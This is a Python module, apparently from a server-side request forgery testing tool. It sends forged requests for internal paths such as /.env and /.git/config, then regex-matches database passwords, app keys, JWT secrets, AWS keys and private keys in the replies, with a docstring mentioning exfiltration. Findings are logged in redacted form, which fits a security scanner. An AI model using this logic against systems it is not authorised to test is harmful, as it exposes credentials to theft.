from __future__ import annotations

import re

from ..core.request_template import RequestTemplate
from ..core.results import redact_secret
from ..utils.logging import logger
from .base import BaseModule


class FileReadModule(BaseModule):
    name = "file_read"

    async def execute(self, template: RequestTemplate) -> None:
        paths = self.options.get("paths", ["/.env", "/.git/config", "/routes/web.php"])
        logger.info("starting_file_read", paths=paths)

        for path in paths:
            target = f"http://127.0.0.1{path}"
            payload = self.build_payload(target)

            try:
                response = await self.send_payload(template, payload)
                if response.status_code == 200 and len(response.text) > 0:
                    self.record_finding(
                        title="Internal path returned response body",
                        severity="low",
                        target=target,
                        template=template,
                        evidence={"path": path, "bytes": len(response.content)},
                        response=response,
                    )
                    self._extract_secrets(path, response.text, template, target, response)
                else:
                    logger.debug("file_read_empty_or_error", path=path, status=response.status_code)
            except Exception as e:
                logger.warning("file_read_failed", path=path, error=str(e))

    def _extract_secrets(
        self,
        path: str,
        content: str,
        template: RequestTemplate,
        target: str,
        response,
    ) -> None:
        """Parse known secret patterns and log them (or store for exfiltration)."""
        patterns = {
            "DB_PASSWORD": r'DB_PASSWORD\s*=\s*(\S+)',
            "APP_KEY": r'APP_KEY\s*=\s*(\S+)',
            "JWT_SECRET": r'JWT_SECRET\s*=\s*(\S+)',
            "AWS_ACCESS_KEY_ID": r'AKIA[0-9A-Z]{16}',
            "GCP_PRIVATE_KEY": r'-----BEGIN PRIVATE KEY-----',
        }
        for key, pattern in patterns.items():
            matches = re.findall(pattern, content)
            for match in matches:
                fingerprint = redact_secret(match)
                logger.warning("secret_found", file=path, secret_type=key, fingerprint=fingerprint)
                self.record_finding(
                    title="Potential secret material exposed",
                    severity="high",
                    target=target,
                    template=template,
                    evidence={
                        "path": path,
                        "secret_type": key,
                        "fingerprint": fingerprint,
                    },
                    response=response,
                )
